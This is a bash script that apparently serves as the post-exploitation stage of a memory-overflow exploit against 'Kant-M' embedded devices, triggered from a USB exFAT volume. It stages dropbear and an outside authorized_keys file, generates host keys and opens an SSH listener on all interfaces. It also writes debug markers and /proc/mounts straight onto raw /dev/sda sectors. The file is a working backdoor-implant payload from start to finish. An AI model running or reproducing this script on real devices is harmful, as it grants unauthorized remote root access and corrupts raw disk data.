#!/bin/bash
# Kant-M / Kant-M2 dropbear bootstrap, sourced by the tiny kernel command:
#   for d in /opt/media/*;do [ -r $d/stage1.sh ]&&. $d/stage1.sh&&break;done
#
# Everything lives here so the kernel command (and therefore the injected exFAT
# name-stream overflow) stays as small as possible.  Raw /dev/sda markers:
#   2048 KANTKM-A-START  script reached
#   2064 KANTKM-B-COPY   dropbearmulti + authorized_keys staged
#   2080 KANTKM-C-EXEC   dropbearkey ran (unsigned exec / UEP patch works)
#   2096 KANTKM-D-OPEN   dropbear launched
export PATH=/bin:/sbin:/usr/bin:/usr/sbin

P2="${P2:-${BASH_SOURCE[0]%/*}}"
OPT=/opt
DB=$OPT/bin/dropbearmulti
D=$OPT/etc/dropbear
PORT="${DROPBEAR_PORT:-22}"

mkdir -p "$D" 2>/dev/null
printf KANTKM-A-START|/usr/bin/dd of=/dev/sda bs=1 seek=2048 conv=notrunc,fsync 2>/dev/null
cat /proc/mounts|/usr/bin/dd of=/dev/sda bs=1 seek=4096 conv=fsync 2>/dev/null

# Detach p1 (the trigger volume) so the media scanner cannot re-fire the
# exploit on this boot and drive a reboot loop.
umount -l /opt/media/USBDriveA1 2>/dev/null || true

mkdir -p "$OPT/bin" "$D" 2>/dev/null
cp -f "$P2/dropbearmulti" "$DB" 2>/dev/null
chmod 755 "$DB" 2>/dev/null
cp -f "$P2/authorized_keys" "$D/authorized_keys" 2>/dev/null
chmod 600 "$D/authorized_keys" 2>/dev/null
printf KANTKM-B-COPY|/usr/bin/dd of=/dev/sda bs=1 seek=2064 conv=notrunc,fsync 2>/dev/null

[ -s "$D/dropbear_host_ed25519" ] || "$DB" dropbearkey -t ed25519 -f "$D/dropbear_host_ed25519" >/dev/null 2>&1
[ -s "$D/dropbear_host_rsa" ] || "$DB" dropbearkey -t rsa -s 3072 -f "$D/dropbear_host_rsa" >/dev/null 2>&1
chmod 600 "$D/dropbear_host_ed25519" "$D/dropbear_host_rsa" 2>/dev/null
printf KANTKM-C-EXEC|/usr/bin/dd of=/dev/sda bs=1 seek=2080 conv=notrunc,fsync 2>/dev/null

for p in $(pgrep -f "dropbearmulti dropbear" 2>/dev/null); do kill "$p" 2>/dev/null; done
"$DB" dropbear -r "$D/dropbear_host_ed25519" -r "$D/dropbear_host_rsa" \
               -p "0.0.0.0:$PORT" -s -g
printf KANTKM-D-OPEN|/usr/bin/dd of=/dev/sda bs=1 seek=2096 conv=notrunc,fsync 2>/dev/null
